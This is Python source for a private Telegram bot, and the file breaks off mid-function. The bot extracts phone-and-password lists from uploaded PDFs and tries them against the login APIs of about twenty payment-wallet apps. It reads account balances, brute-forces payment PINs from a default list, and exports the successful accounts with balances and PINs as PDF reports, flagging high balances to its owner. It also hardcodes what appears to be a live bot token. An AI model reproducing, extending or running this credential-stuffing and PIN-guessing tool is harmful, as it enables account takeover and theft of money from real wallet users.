import io
import re
import json
import sqlite3
import asyncio
import hashlib
import traceback
import os
import uuid
from datetime import datetime
from functools import wraps
import PyPDF2
import pdfplumber
import aiohttp
from reportlab.lib.pagesizes import A4
from reportlab.platypus import SimpleDocTemplate, Table, TableStyle, PageBreak
from reportlab.lib import colors
from reportlab.lib.units import inch
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ConversationHandler, CallbackQueryHandler, ContextTypes
from telegram.error import RetryAfter, TimedOut, NetworkError, Forbidden

# ==================== CONFIGURATION ====================
BOT_TOKEN = "9022766459:AAFhlgpnzfJIgQsHzacckMAX3IZldpb5PB8"
OWNER_ID = 6723179901

FIXED_DELAY = 3.0
DEFAULT_PINS = ["000000", "123456", "112233"]
PIN_DELAY = 0.6
ACCOUNT_DELAY = 3.5

BABY_RESULTS_DIR = "baby_results"
BABY_PROGRESS_FILE = os.path.join(BABY_RESULTS_DIR, "progress.json")
os.makedirs(BABY_RESULTS_DIR, exist_ok=True)

DOX_RESULTS_DIR = "dox_results"
DOX_PROGRESS_FILE = os.path.join(DOX_RESULTS_DIR, "progress.json")
DOX_HITS_FILE = os.path.join(DOX_RESULTS_DIR, "hits_backup.txt")
DOX_FINAL_PDF = os.path.join(DOX_RESULTS_DIR, "FINAL_COMBINED_PINS.pdf")
os.makedirs(DOX_RESULTS_DIR, exist_ok=True)

CUSTOM_APIS_FILE = "custom_apis.json"
DB_PATH = "bot_database.db"

user_data_store = {}
user_tasks = {}

# ==================== STATES ====================
ROUTER = 0
BABY_API_SELECT, BABY_PDF = 1, 2
DOX_MODE, DOX_API_SELECT, DOX_PDF = 10, 11, 12
API_MENU, API_ADD, API_EDIT_SELECT, API_EDIT_DATA, API_REMOVE_SELECT = 20, 21, 22, 23, 24
WAIT_NUM_API, WAIT_NUM_INPUT = 30, 31

# ==================== DEFAULT APIs ====================
DEFAULT_APIS = {
    "penguinpay": {"name": "PenguinPay", "login_url": "https://api.penguinpay-app.com/app/auth/login", "wallet_url": "https://api.penguinpay-app.com/app/user/account/wallet", "origin": "https://app-web.penguinpay-app.com", "referer": "https://app-web.penguinpay-app.com/"},
    "showpay": {"name": "ShowPay", "login_url": "https://api.showpay-web.com/app/auth/login", "wallet_url": "https://api.showpay-web.com/app/user/account/wallet", "origin": "https://app-web.showpay-web.com", "referer": "https://app-web.showpay-web.com/"},
    "atg": {"name": "ATG", "login_url": "https://api.atg-game.com/app/auth/login", "wallet_url": "https://api.atg-game.com/app/user/account/wallet", "origin": "https://app-web.atg-game.com", "referer": "https://app-web.atg-game.com"},
    "rs": {"name": "RS", "login_url": "https://api.rswallet-api.com/app/auth/login", "wallet_url": "https://api.rswallet-api.com/app/user/account/wallet", "origin": "https://app-web.rswallet-api.com", "referer": "https://app-web.rswallet-api.com"},
    "swift": {"name": "Swift", "login_url": "https://api.swiftwallet-app.com/app/auth/login", "wallet_url": "https://api.swiftwallet-app.com/app/user/account/wallet", "origin": "https://app-web.swiftwallet-app.com", "referer": "https://app-web.swiftwallet-app.com/login"},
    "miller": {"name": "Miller", "login_url": "https://api.millerpay-app.com/app/auth/login", "wallet_url": "https://api.millerpay-app.com/app/user/account/wallet", "origin": "https://app-web.millerpay-app.com", "referer": "https://app-web.millerpay-app.com"},
    "top": {"name": "Top", "login_url": "https://api.toppay-web.com/app/auth/login", "wallet_url": "https://api.toppay-web.com/app/user/account/wallet", "origin": "https://app.toppay-web.com", "referer": "https://app.toppay-web.com/"},
    "smart": {"name": "Smart", "login_url": "https://api.smartwallet-app.com/app/auth/login", "wallet_url": "https://api.smartwallet-app.com/app/user/account/wallet", "origin": "https://app-web.smartwallet-app.com", "referer": "https://app-web.smartwallet-app.com/login"},
    "east": {"name": "East", "login_url": "https://api.eastpay-wallet.com/app/auth/login", "wallet_url": "https://api.eastpay-wallet.com/app/user/account/wallet", "origin": "https://app-web.eastpay-wallet.com", "referer": "https://app-web.eastpay-wallet.com"},
    "paysetu": {"name": "Paysetu", "login_url": "https://api.paysetu-app.com/app/auth/login", "wallet_url": "https://api.paysetu-app.com/app/user/account/wallet", "origin": "https://app-web.paysetu-app.com", "referer": "https://app-web.paysetu-app.com/login"},
    "autumn": {"name": "Autumn", "login_url": "https://api.masalape.com/app/auth/login", "wallet_url": "https://api.masalape.com/app/user/account/wallet", "origin": "https://app-web.autumnpe.com", "referer": "https://app-web.autumnpe.com/login?code=farnmoneyn5t"},
    "mobius": {"name": "Mobius", "login_url": "https://api.mobiuspe-app.com/app/auth/login", "wallet_url": "https://api.mobiuspe-app.com/app/user/account/wallet", "origin": "https://app-web.mobiuspe-app.com", "referer": "https://app-web.mobiuspe-app.com/login?code=earnmoney4gb"},
    "tata": {"name": "Tata", "login_url": "https://api.tatapay-web.com/app/auth/login", "wallet_url": "https://api.tatapay-web.com/app/user/account/wallet", "origin": "https://app-web.tatapay-web.com", "referer": "https://app-web.tatapay-web.com/login?code=0dashowpa4ry"},
    "o": {"name": "O", "login_url": "https://api.opay-app.com/app/auth/login", "wallet_url": "https://api.opay-app.com/app/user/account/wallet", "origin": "https://app-web.opay-app.com", "referer": "https://app-web.opay-app.com/login"},
    "shark": {"name": "Shark", "login_url": "https://api.sharkpay-app.com/app/auth/login", "wallet_url": "https://api.sharkpay-app.com/app/user/account/wallet", "origin": "https://app-web.sharkpay-app.com", "referer": "https://app-web.sharkpay-app.com/login"},
    "ola": {"name": "Ola", "login_url": "https://api.app-olapay.com/app/auth/login", "wallet_url": "https://api.app-olapay.com/app/user/account/wallet", "origin": "https://app-web.app-olapay.com", "referer": "https://app-web.app-olapay.com/login"},
    "hoyo": {"name": "Hoyo", "login_url": "https://api.hoyopay-app.com/app/auth/login", "wallet_url": "https://api.hoyopay-app.com/app/user/account/wallet", "origin": "https://app-web.hoyopay-app.com", "referer": "https://app-web.hoyopay-app.com/login"},
    "gopay": {"name": "Gopay", "login_url": "https://api.gopay-web.com/app/auth/login", "wallet_url": "https://api.gopay-web.com/app/user/account/wallet", "origin": "https://app-web.gopay-web.com", "referer": "https://app-web.gopay-web.com/login"},
    "sp": {"name": "SP", "login_url": "https://api.show-game.com/app/auth/login", "wallet_url": "https://api.show-game.com/app/user/account/wallet", "origin": "https://app-web.show-game.com", "referer": "https://app-web.show-game.com/login"},
    "spring": {"name": "Spring", "login_url": "https://api.springpay-app.com/app/auth/login", "wallet_url": "https://api.springpay-app.com/app/user/account/wallet", "origin": "https://app-web.springpay-app.com", "referer": "https://app-web.springpay-app.com/login"},
    "knight": {"name": "Knight", "login_url": "https://api.knightpay-web.com/app/auth/login", "wallet_url": "https://api.knightpay-web.com/app/user/account/wallet", "origin": "https://app-web.knightpay-web.com", "referer": "https://app-web.knightpay-web.com/"},
}

# ==================== SECURITY ====================
def owner_only(func):
    @wraps(func)
    async def wrapper(update: Update, context, *args, **kwargs):
        user_id = 0
        try:
            if update.effective_user:
                user_id = update.effective_user.id
            elif update.callback_query and update.callback_query.from_user:
                user_id = update.callback_query.from_user.id
        except Exception:
            user_id = 0

        if int(user_id) != OWNER_ID:
            try:
                if update.callback_query:
                    await update.callback_query.answer("🚫 Access Denied.", show_alert=True)
                elif update.message:
                    await update.message.reply_text("🚫 Access Denied. Private Bot.")
            except Exception:
                pass
            return ConversationHandler.END
        return await func(update, context, *args, **kwargs)
    return wrapper

async def safe_send(func, *args, max_retries=5, **kwargs):
    if func is None:
        return None
    for attempt in range(max_retries):
        try:
            return await func(*args, **kwargs)
        except RetryAfter as e:
            try:
                await asyncio.sleep(getattr(e, "retry_after", 3) + 2)
            except Exception:
                await asyncio.sleep(5)
        except (TimedOut, NetworkError):
            await asyncio.sleep(5)
        except Forbidden:
            return None
        except Exception:
            await asyncio.sleep(3)
    return None

# ==================== HELPERS ====================
def log(msg):
    try:
        print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")
    except Exception:
        pass

def clean_string(text):
    try:
        if text is None:
            return ""
        text = str(text).strip()
        if text.startswith("'"):
            text = text[1:]
        if text.endswith("'"):
            text = text[:-1]
        return text.strip()
    except Exception:
        return ""

def clean_phone(phone_str):
    try:
        phone_str = clean_string(phone_str)
        digits = re.sub(r"\D", "", str(phone_str))
        if len(digits) == 12 and digits.startswith("91"):
            return digits[2:]
        if len(digits) == 10:
            return digits
        if len(digits) > 10:
            return digits[-10:]
        return None
    except Exception:
        return None

def find_key(obj, key):
    try:
        if isinstance(obj, dict):
            for k, v in obj.items():
                if k == key:
                    return v
                r = find_key(v, key)
                if r is not None:
                    return r
        elif isinstance(obj, list):
            for it in obj:
                r = find_key(it, key)
                if r is not None:
                    return r
    except Exception:
        pass
    return None

def extract_session_key(res):
    try:
        if not isinstance(res, dict):
            return None
        sk = find_key(res, "sessionKey")
        if not sk:
            at = find_key(res, "app-token") or find_key(res, "appToken")
            if at and isinstance(at, str):
                try:
                    sk = json.loads(at).get("sessionKey")
                except Exception:
                    pass
        if not sk:
            sk = find_key(res, "token") or find_key(res, "accessToken")
        return sk if sk else None
    except Exception:
        return None

def extract_user_id(res):
    try:
        return find_key(res, "userId") or find_key(res, "user_id") or find_key(res, "uid") or find_key(res, "id")
    except Exception:
        return None

def generate_signature(data, session_key):
    try:
        sorted_items = sorted(data.items())
        query_string = "&".join([f"{k}={v}" for k, v in sorted_items])
        return hashlib.md5(f"{query_string}&{session_key}".encode()).hexdigest()
    except Exception:
        return ""

# ==================== API CONTROL ====================
def load_custom_apis():
    try:
        if os.path.exists(CUSTOM_APIS_FILE):
            with open(CUSTOM_APIS_FILE, "r") as f:
                data = json.load(f)
                return data if isinstance(data, dict) else {}
    except Exception as e:
        log(f"load_custom_apis err: {e}")
    return {}

def save_custom_apis(custom_apis):
    try:
        with open(CUSTOM_APIS_FILE, "w") as f:
            json.dump(custom_apis, f, indent=2)
        return True
    except Exception as e:
        log(f"save_custom_apis err: {e}")
        return False

def get_all_apis():
    apis = {}
    try:
        for k, v in DEFAULT_APIS.items():
            if isinstance(v, dict):
                apis[k] = v
    except Exception as e:
        log(f"get_all_apis default err: {e}")
    try:
        custom = load_custom_apis()
        for k, v in custom.items():
            if not isinstance(v, dict):
                continue
            if v.get("deleted"):
                apis.pop(k, None)
            else:
                if all(field in v for field in ("name", "login_url")):
                    apis[k] = v
    except Exception as e:
        log(f"get_all_apis custom err: {e}")
    return apis

# ==================== DB HELPERS ====================
def init_database():
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("CREATE TABLE IF NOT EXISTS hits (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, api_key TEXT, api_name TEXT, phone TEXT, password TEXT, balance TEXT, user_id_val TEXT, pin TEXT, timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)")
        conn.commit()
        conn.close()
        log("DB initialized")
    except Exception as e:
        log(f"init_database err: {e}")

def save_hit(user_id, api_key, api_name, phone, password, balance, user_id_val="N/A", pin="N/A"):
    try:
        conn = sqlite3.connect(DB_PATH)
        conn.execute("INSERT INTO hits (user_id, api_key, api_name, phone, password, balance, user_id_val, pin) VALUES (?,?,?,?,?,?,?,?)",
                     (user_id, str(api_key), str(api_name), str(phone), str(password), str(balance), str(user_id_val), str(pin)))
        conn.commit()
        conn.close()
    except Exception as e:
        log(f"save_hit err: {e}")

def get_hits_for_api(user_id, api_key):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT phone, password, balance, user_id_val FROM hits WHERE user_id=? AND api_key=?", (user_id, api_key))
        rows = c.fetchall()
        conn.close()
        return [{"phone": r[0], "password": r[1], "balance": r[2], "user_id": r[3]} for r in rows]
    except Exception as e:
        log(f"get_hits_for_api err: {e}")
        return []

def clear_hits(user_id, api_key=None):
    try:
        conn = sqlite3.connect(DB_PATH)
        if api_key:
            conn.execute("DELETE FROM hits WHERE user_id=? AND api_key=?", (user_id, api_key))
        else:
            conn.execute("DELETE FROM hits WHERE user_id=?", (user_id,))
        conn.commit()
        conn.close()
    except Exception as e:
        log(f"clear_hits err: {e}")

# ==================== PDF PARSERS ====================
def baby_extract_pdf(pdf_bytes):
    credentials = []
    try:
        current_phone = None
        current_password = None
        try:
            reader = PyPDF2.PdfReader(io.BytesIO(pdf_bytes))
        except Exception as e:
            log(f"Baby PDF read err: {e}")
            return []
        for page in reader.pages:
            try:
                text = page.extract_text()
            except Exception:
                continue
            if not text:
                continue
            for line in text.split("\n"):
                try:
                    line = clean_string(line.strip())
                    if not line:
                        continue
                    numbers = re.findall(r"\b\d{10}\b", line)
                    if numbers:
                        for num in numbers:
                            cleaned = clean_phone(num)
                            if cleaned:
                                if current_phone and current_password:
                                    credentials.append({"phone": current_phone, "password": current_password})
                                current_phone = cleaned
                                current_password = None
                                remaining = re.sub(r"\b\d{10}\b", "", line).strip()
                                if remaining:
                                    current_password = clean_string(remaining)
                    else:
                        cleaned_line = clean_string(line)
                        if current_phone and not current_password:
                            current_password = cleaned_line
                        elif current_phone and current_password:
                            credentials.append({"phone": current_phone, "password": current_password})
                            current_phone = None
                            current_password = None
                except Exception:
                    continue
            if current_phone and current_password:
                credentials.append({"phone": current_phone, "password": current_password})
                current_phone = None
                current_password = None
    except Exception as e:
        log(f"baby_extract_pdf outer err: {e}")
    return credentials

def dox_extract_pdf(pdf_bytes):
    credentials = []
    seen = set()
    temp_path = None

    def add_cred(phone, password, pin):
        try:
            phone = clean_phone(phone)
            if not phone:
                return
            password = clean_string(password)
            if not password:
                return
            pin_str = str(pin) if pin else "000000"
            pin_str = pin_str if re.fullmatch(r'\d{4,6}', pin_str) else "000000"
            k = (phone, password, pin_str)
            if k not in seen:
                seen.add(k)
                credentials.append({"phone": phone, "password": password, "pin": pin_str})
        except Exception:
            pass

    try:
        temp_path = os.path.join(DOX_RESULTS_DIR, f"temp_{uuid.uuid4().hex[:8]}.pdf")
        try:
            with open(temp_path, "wb") as f:
                f.write(pdf_bytes)
        except Exception as e:
            log(f"dox temp write err: {e}")
            temp_path = None

        if temp_path:
            try:
                with pdfplumber.open(temp_path) as pdf:
                    for page in pdf.pages:
                        try:
                            tables = page.extract_tables()
                        except Exception:
                            tables = []
                        if tables:
                            for table in tables:
                                if not table:
                                    continue
                                for row in table:
                                    try:
                                        if not row or len(row) < 2:
                                            continue
                                        row_data = [clean_string(str(c).replace('\n', ' ').strip()) if c else "" for c in row]
                                        phone = next((p for p in (clean_phone(c) for c in row_data) if p), None)
                                        if not phone:
                                            continue
                                        password, pin = "", "000000"
                                        if len(row_data) >= 3:
                                            password = row_data[1]
                                            if re.fullmatch(r'\d{4,6}', row_data[2]):
                                                pin = row_data[2]
                                        elif len(row_data) == 2:
                                            password = row_data[1]
                                            m = re.search(r'\s+(\d{6})$', password)
                                            if m:
                                                pin = m.group(1)
                                                password = password[:m.start()].strip()
                                        if password:
                                            add_cred(phone, password, pin)
                                    except Exception:
                                        continue
                        try:
                            text = page.extract_text()
                        except Exception:
                            text = None
                        if text:
                            for line in text.split("\n"):
                                try:
                                    line = clean_string(line.strip())
                                    if not line:
                                        continue
                                    m = re.search(r'\b(\d{10})\b', line)
                                    if m:
                                        phone, rest = m.group(1), line[m.end():].strip()
                                        if not rest:
                                            continue
                                        m_pin = re.search(r'\s+(\d{6})$', rest)
                                        if m_pin:
                                            add_cred(phone, rest[:m_pin.start()].strip(), m_pin.group(1))
                                        else:
                                            add_cred(phone, rest, "000000")
                                except Exception:
                                    continue
            except Exception as e:
                log(f"pdfplumber err: {e}")
            finally:
                try:
                    if temp_path and os.path.exists(temp_path):
                        os.remove(temp_path)
                except Exception:
                    pass

        if not credentials:
            try:
                reader = PyPDF2.PdfReader(io.BytesIO(pdf_bytes))
                current_phone = None
                current_password = None
                current_pin = "000000"
                for page in reader.pages:
                    try:
                        text = page.extract_text()
                    except Exception:
                        continue
                    if not text:
                        continue
                    for line in text.split("\n"):
                        try:
                            line = clean_string(line.strip())
                            if not line:
                                continue
                            numbers = re.findall(r"\b\d{10}\b", line)
                            if numbers:
                                for num in numbers:
                                    cleaned = clean_phone(num)
                                    if cleaned:
                                        if current_phone and current_password:
                                            add_cred(current_phone, current_password, current_pin)
                                            current_pin = "000000"
                                        current_phone = cleaned
                                        current_password = None
                                        remaining = re.sub(r"\b\d{10}\b", "", line).strip()
                                        if remaining:
                                            m = re.search(r'\b(\d{6})\s*$', remaining)
                                            if m:
                                                current_pin = m.group(1)
                                                current_password = clean_string(remaining[:m.start()].strip())
                                            else:
                                                current_password = clean_string(remaining)
                            else:
                                cleaned_line = clean_string(line)
                                if current_phone and not current_password:
                                    if re.fullmatch(r'\d{6}', cleaned_line):
                                        current_pin = cleaned_line
                                    else:
                                        current_password = cleaned_line
                                elif current_phone and current_password:
                                    add_cred(current_phone, current_password, current_pin)
                                    current_phone = None
                                    current_password = None
                                    current_pin = "000000"
                        except Exception:
                            continue
                    if current_phone and current_password:
                        add_cred(current_phone, current_password, current_pin)
                        current_phone = None
                        current_password = None
                        current_pin = "000000"
            except Exception as e:
                log(f"PyPDF2 fallback err: {e}")
    except Exception as e:
        log(f"dox_extract_pdf outer err: {e}")
    return credentials

# ==================== CORE LOGIC ====================
async def check_single_account(session, api_info, phone, password, mode, pin_arg=None):
    try:
        if not isinstance(api_info, dict):
            return None, "Invalid API"
        origin = api_info.get("origin", "")
        referer = api_info.get("referer", "")
        login_url = api_info.get("login_url", "")
        wallet_url = api_info.get("wallet_url", "")
        if not login_url:
            return None, "No login URL"

        pin_url = login_url.replace("/app/auth/login", "/app/secure/pin/verify")
        headers = {"accept": "application/json", "content-type": "application/json;charset=UTF-8",
                   "origin": origin, "referer": referer, "user-agent": "Mozilla/5.0"}

        try:
            async with session.post(login_url, json={"phone": phone, "password": password}, headers=headers, timeout=15) as resp:
                try:
                    res = await resp.json()
                except Exception:
                    return None, "Bad JSON"
                if not isinstance(res, dict):
                    return None, "Bad response"
                if resp.status != 200 or res.get("code") != 200:
                    return None, "Login Fail"
                sk = extract_session_key(res)
                uid = extract_user_id(res)
                if not sk or not uid:
                    return None, "Token missing"
        except Exception as e:
            return None, f"Login: {str(e)[:40]}"

        balance = "0.00"
        if wallet_url:
            try:
                w_payload = {"ts": int(datetime.now().timestamp() * 1000),
                             "userId": int(uid) if str(uid).isdigit() else uid}
                w_headers = {**headers, "signature": generate_signature(w_payload, sk)}
                async with session.post(wallet_url, json=w_payload, headers=w_headers, timeout=10) as wresp:
                    try:
                        wres = await wresp.json()
                    except Exception:
                        wres = {}
                    if isinstance(wres, dict) and wres.get("code") == 200:
                        data = wres.get("data", {})
                        bal = find_key(data, "xtoken") or find_key(data, "balance")
                        if bal is not None:
                            try:
                                balance = f"{float(bal):.2f}"
                            except Exception:
                                pass
            except Exception:
                pass

        if mode == "TC":
            return {"type": "balance", "balance": balance}, None

        if mode == "TP":
            pins_to_try = DEFAULT_PINS if pin_arg == "guess" else [str(pin_arg)]
            correct_pin = ""
            pin_log = []
            for pin in pins_to_try:
                try:
                    p_payload = {"pinCode": pin, "ts": int(datetime.now().timestamp() * 1000),
                                 "userId": int(uid) if str(uid).isdigit() else uid}
                    p_headers = {**headers, "signature": generate_signature(p_payload, sk)}
                    async with session.post(pin_url, json=p_payload, headers=p_headers, timeout=10) as presp:
                        try:
                            pres = await presp.json()
                        except Exception:
                            pin_log.append(f"{pin}=BadJSON")
                            continue
                        if not isinstance(pres, dict):
                            pin_log.append(f"{pin}=BadResp")
                            continue
                        if presp.status == 200 and pres.get("code") == 200:
                            correct_pin = pin
                            pin_log.append(f"{pin}=OK")
                            break
                        msg = str(pres.get("message", "")).lower()
                        if "not bound" in msg:
                            pin_log.append(f"{pin}=NotBound")
                            break
                        elif "frequent" in msg or "rate" in msg:
                            correct_pin = "Rate Limited"
                            pin_log.append(f"{pin}=RateLimit")
                            break
                        else:
                            pin_log.append(f"{pin}=Fail")
                except Exception:
                    pin_log.append(f"{pin}=Error")
                try:
                    await asyncio.sleep(PIN_DELAY)
                except Exception:
                    pass
            return {"type": "pin", "pin": correct_pin, "balance": balance, "pin_log": ", ".join(pin_log)}, None

        return None, "Unknown mode"
    except Exception as e:
        return None, f"Err: {str(e)[:40]}"

# ==================== PDF GENERATORS ====================
def generate_api_pdf(successful_accounts, api_name):
    try:
        if not successful_accounts:
            return None, None
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        pdf_buf = io.BytesIO()
        doc = SimpleDocTemplate(pdf_buf, pagesize=A4)
        try:
            successful_accounts.sort(key=lambda x: float(x.get("balance", 0) or 0), reverse=True)
        except Exception:
            pass
        elements = []
        for chunk_start in range(0, len(successful_accounts), 500):
            chunk = successful_accounts[chunk_start:chunk_start + 500]
            data = [["Phone Number", "Password", "Balance", "User ID"]]
            for s in chunk:
                data.append([str(s.get("phone", "")), str(s.get("password", "")),
                             str(s.get("balance", "0")), str(s.get("user_id", "N/A"))])
            table = Table(data, colWidths=[1.8*inch, 1.5*inch, 1.2*inch, 1*inch], repeatRows=1)
            table.setStyle(TableStyle([
                ("BACKGROUND", (0, 0), (-1, 0), colors.grey),
                ("TEXTCOLOR", (0, 0), (-1, 0), colors.whitesmoke),
                ("ALIGN", (0, 0), (-1, -1), "CENTER"),
                ("FONTNAME", (0, 0), (-1, 0), "Helvetica-Bold"),
                ("BACKGROUND", (0, 1), (-1, -1), colors.beige),
                ("GRID", (0, 0), (-1, -1), 0.5, colors.black),
                ("FONTSIZE", (0, 0), (-1, -1), 8)
            ]))
            elements.append(table)
            if chunk_start + 500 < len(successful_accounts):
                elements.append(PageBreak())
        doc.build(elements)
        return pdf_buf.getvalue(), f"{api_name}_success_{timestamp}.pdf"
    except Exception as e:
        log(f"generate_api_pdf err: {e}")
        return None, None

def generate_dox_result_pdf(results, api_name):
    try:
        if not results:
            return None, None
        buf = io.BytesIO()
        doc = SimpleDocTemplate(buf, pagesize=A4)
        data = [["Phone", "Password", "Balance", "PIN"]]
        for r in results:
            data.append([str(r.get("phone", "")), str(r.get("password", "")),
                         str(r.get("balance", "0")), str(r.get("pin", ""))])
        table = Table(data, colWidths=[1.5*inch, 1.5*inch, 1.2*inch, 1.2*inch], repeatRows=1)
        table.setStyle(TableStyle([
            ("BACKGROUND", (0, 0), (-1, 0), colors.darkgrey),
            ("TEXTCOLOR", (0, 0), (-1, 0), colors.whitesmoke),
            ("ALIGN", (0, 0), (-1, -1), "CENTER"),
            ("FONTNAME", (0, 0), (-1, 0), "Helvetica-Bold"),
            ("BACKGROUND", (0, 1), (-1, -1), colors.beige),
            ("GRID", (0, 0), (-1, -1), 1, colors.black)
        ]))
        doc.build([table])
        return buf.getvalue(), f"{api_name}_Results.pdf"
    except Exception as e:
        log(f"generate_dox_result_pdf err: {e}")
        return None, None

def generate_dox_skipped_pdf(skipped, api_name):
    try:
        if not skipped:
            return None, None
        buf = io.BytesIO()
        doc = SimpleDocTemplate(buf, pagesize=A4)
        data = [["Phone", "Password"]]
        for r in skipped:
            data.append([str(r.get("phone", "")), str(r.get("password", ""))])
        table = Table(data, colWidths=[2.5*inch, 3*inch], repeatRows=1)
        table.setStyle(TableStyle([
            ("BACKGROUND", (0, 0), (-1, 0), colors.darkred),
            ("TEXTCOLOR", (0, 0), (-1, 0), colors.whitesmoke),
            ("ALIGN", (0, 0), (-1, -1), "CENTER"),
            ("FONTNAME", (0, 0), (-1, 0), "Helvetica-Bold"),
            ("BACKGROUND", (0, 1), (-1, -1), colors.lightgrey),
            ("GRID", (0, 0), (-1, -1), 1, colors.black)
        ]))
        doc.build([table])
        return buf.getvalue(), f"{api_name}_Skipped.pdf"
    except Exception as e:
        log(f"generate_dox_skipped_pdf err: {e}")
        return None, None

def generate_dox_final_pdf(final_hits):
    try:
        buf = io.BytesIO()
        doc = SimpleDocTemplate(buf, pagesize=A4)
        data = [["Phone", "Password", "PIN", "Found In APIs"]]
        sorted_items = sorted(final_hits.items(), key=lambda x: str(x[1].get("phone", "")))
        for k, v in sorted_items:
            apis_val = v.get("apis", [])
            apis_str = ", ".join(sorted(apis_val)) if isinstance(apis_val, set) else str(apis_val)
            data.append([str(v.get("phone", "")), str(v.get("password", "")),
                         str(v.get("pin", "")), apis_str])
        if len(data) == 1:
            data.append(["No verified PINs yet", "-", "-", "-"])
        table = Table(data, colWidths=[1.2*inch, 1.2*inch, 0.8*inch, 2.2*inch], repeatRows=1)
        table.setStyle(TableStyle([
            ("BACKGROUND", (0, 0), (-1, 0), colors.darkblue),
            ("TEXTCOLOR", (0, 0), (-1, 0), colors.whitesmoke),
            ("ALIGN", (0, 0), (-1, -1), "CENTER"),
            ("FONTNAME", (0, 0), (-1, 0), "Helvetica-Bold"),
            ("BACKGROUND", (0, 1), (-1, -1), colors.lightgreen),
            ("GRID", (0, 0), (-1, -1), 1, colors.black),
            ("FONTSIZE", (0, 0), (-1, -1), 8)
        ]))
        doc.build([table])
        pdf_bytes = buf.getvalue()
        try:
            with open(DOX_FINAL_PDF, "wb") as f:
                f.write(pdf_bytes)
        except Exception as e:
            log(f"save final pdf err: {e}")
        return pdf_bytes, "FINAL_COMBINED_PINS.pdf"
    except Exception as e:
        log(f"generate_dox_final_pdf err: {e}")
        return None, None

# ==================== PROGRESS ====================
def load_dox_hits():
    hits = {}
    try:
        if not os.path.exists(DOX_HITS_FILE):
            return hits
        with open(DOX_HITS_FILE, "r", encoding="utf-8") as f:
            for line in f:
                try:
                    parts = line.strip().split("|")
                    if len(parts) >= 4:
                        hits[(parts[0], parts[1], parts[2])] = {
                            "phone": parts[0], "password": parts[1], "pin": parts[2],
                            "apis": set(parts[3].split(","))
                        }
                except Exception:
                    continue
    except Exception as e:
        log(f"load_dox_hits err: {e}")
    return hits

def append_dox_hit(phone, password, pin, api_name):
    try:
        existing = load_dox_hits()
        key = (phone, password, pin)
        if key in existing and api_name in existing[key]["apis"]:
            return False
        if key in existing:
            existing[key]["apis"].add(api_name)
        else:
            existing[key] = {"phone": phone, "password": password, "pin": pin, "apis": {api_name}}
        with open(DOX_HITS_FILE, "w", encoding="utf-8") as f:
            for k, v in existing.items():
                f.write(f"{v['phone']}|{v['password']}|{v['pin']}|{','.join(sorted(v['apis']))}\n")
        return True
    except Exception as e:
        log(f"append_dox_hit err: {e}")
        return False

def save_baby_progress(creds, progress_dict):
    try:
        with open(BABY_PROGRESS_FILE, "w") as f:
            json.dump({"creds": creds, "apis": list(progress_dict.keys()), "progress": progress_dict}, f)
    except Exception as e:
        log(f"save_baby_progress err: {e}")

def load_baby_progress():
    try:
        if not os.path.exists(BABY_PROGRESS_FILE):
            return None
        with open(BABY_PROGRESS_FILE, "r") as f:
            return json.load(f)
    except Exception as e:
        log(f"load_baby_progress err: {e}")
        return None

def save_dox_progress(user_id, creds, apis, mode, progress_dict):
    try:
        data = {
            "user_id": user_id,
            "credentials": creds,
            "apis": {k: {"name": v.get("name", k), "done": progress_dict.get(k, {}).get("done", False),
                         "last_index": progress_dict.get(k, {}).get("last_index", 0),
                         "hits": progress_dict.get(k, {}).get("hits", 0)}
                     for k, v in apis.items() if isinstance(v, dict)},
            "mode": mode,
            "status": "running"
        }
        with open(DOX_PROGRESS_FILE, "w") as f:
            json.dump(data, f)
    except Exception as e:
        log(f"save_dox_progress err: {e}")

def load_dox_progress():
    try:
        if not os.path.exists(DOX_PROGRESS_FILE):
            return None
        with open(DOX_PROGRESS_FILE, "r") as f:
            return json.load(f)
    except Exception as e:
        log(f"load_dox_progress err: {e}")
        return None

# ==================== WORKERS ====================
async def run_baby_worker(session, api_key, api_info, creds, progress_dict, update, context, user_id):
    api_name = api_info.get("name", api_key)
    start_index = progress_dict.get(api_key, 0)
    total = len(creds)
    log(f"🚀 [Baby - {api_name}] Started from {start_index}/{total}")
    try:
        for i in range(start_index, total):
            if user_data_store.get(user_id, {}).get("stop_flag"):
                break
            try:
                cred = creds[i]
                res, err = await check_single_account(session, api_info, cred["phone"], cred["password"], mode="TC")
                if res and res.get("type") == "balance":
                    bal_str = res.get("balance", "0.00")
                    save_hit(user_id, api_key, api_name, cred["phone"], cred["password"], bal_str)
                    try:
                        if float(bal_str) >= 1000:
                            await safe_send(context.bot.send_message, user_id,
                                            f"🚨 *HIGH BALANCE!*\n📱 `{cred['phone']}`\n💰 *{bal_str}*\n📡 {api_name}",
                                            parse_mode="Markdown")
                    except Exception:
                        pass
                progress_dict[api_key] = i + 1
                if (i + 1) % 20 == 0 or (i + 1) == total:
                    save_baby_progress(creds, progress_dict)
                await asyncio.sleep(FIXED_DELAY)
            except Exception as e:
                log(f"Baby worker item err [{api_name}]: {e}")
                continue

        db_hits = get_hits_for_api(user_id, api_key)
        successful_accounts = []
        existing = set()
        for h in db_hits:
            try:
                if h["phone"] not in existing:
                    successful_accounts.append(h)
                    existing.add(h["phone"])
            except Exception:
                continue
        if successful_accounts:
            pdf_bytes, filename = generate_api_pdf(successful_accounts, api_name)
            if pdf_bytes and filename:
                await safe_send(context.bot.send_document, chat_id=user_id,
                                document=io.BytesIO(pdf_bytes), filename=filename,
                                caption=f"📁 *{api_name}* Done! ✅ Hits: {len(successful_accounts)}",
                                parse_mode="Markdown")
    except Exception as e:
        log(f"run_baby_worker crash [{api_name}]: {e}")
        traceback.print_exc()

async def run_baby_all(update, context, user_id, creds, apis_dict, resume=False):
    try:
        if resume:
            prog = load_baby_progress()
            if not prog:
                try:
                    await update.message.reply_text("❌ No saved progress.")
                except Exception:
                    pass
                return
            creds = prog.get("creds", [])
            all_apis = get_all_apis()
            apis_dict = {k: all_apis[k] for k in prog.get("apis", []) if k in all_apis}
            progress_dict = prog.get("progress", {})
            if not apis_dict or not creds:
                try:
                    await update.message.reply_text("❌ Saved progress is invalid.")
                except Exception:
                    pass
                return
        else:
            clear_hits(user_id)
